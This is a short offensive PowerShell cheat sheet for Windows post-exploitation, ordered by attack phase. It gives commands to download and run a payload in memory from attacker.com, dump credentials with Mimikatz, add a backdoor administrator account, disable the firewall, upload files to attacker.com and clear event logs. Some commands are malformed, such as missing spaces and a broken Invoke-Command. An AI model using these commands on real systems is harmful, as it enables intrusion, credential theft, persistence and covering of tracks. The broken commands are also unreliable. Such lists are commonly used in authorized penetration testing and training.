# Windows Powershell

## System Reconnaissance

### 1) Enumerate System Information

    Get-WmiObject -Class Win32_OperatingSystem 

### 2) Check for running services

    Get-Service | Where-Object {$_.Status -eq "Running"} 

### 3) Get current network configuration

    Get-NetIPConfiguration 

## User and Group Enumeration

### 1) List local users

    Get-LocalUser 

### 2) List user sessions

    quser 

### 3) List local groups

    Get-LocalGroup 

### 4) List group members

    Get-LocalGroupMember -Group "Administrators" 

## Network Scanning

### 1) Discover live systems

    Test-Connection IP -Count 1 -Quiet 

### 2) Scan for open ports

    1..1024 | % {echo ((new-objectNet.Sockets.TcpClient).Connect("192.168.1.1", $_)) "Port$_ is open"} 


## Exploitation

### 1) Download and execute a payload in memory

    IEX (New-ObjectNet.WebClient).DownloadString('http://attacker.com/payload.ps1') 

## File and Directory Manipulation

### 1) Search for files with sensitive data

    Get-ChildItem -Recurse | Select-String -Pattern"password" 

### 2) Securely delete a file

    (Get-Item "secret.txt").Delete() 

## Credential Harvesting

### 1) Dump credentials from memory

    Import-Module Mimikatz.ps1

    Invoke-Mimikatz -DumpCreds 

## Privilege Escalation

### 1) Check for admin privileges

    ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]"Administrator") 

## Lateral Movement

### 1) Get-Credential

    Invoke-Command -ComputerName TARGET_IP ScriptBlock {COMMAND} -credential 

## Post Exploitation

### 1) Add a backdoor user

    net user /add USERNAME PASSWORD 

### 2) Add your backdoor user to local administrators group

    net Localgroup Administrators USERNAME /add 

## Defensive Evasion

### 1) Disable Firewall

    Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False 

## Data Exfiltration

### 1) Send data to attacking machine

    (New-Object System.Net.WebClient).UploadFile("http://attacker.com/upload", "C:\path\to\data.txt") 

## Log Management

### 1) Clear event logs

    wevtutil cl System 

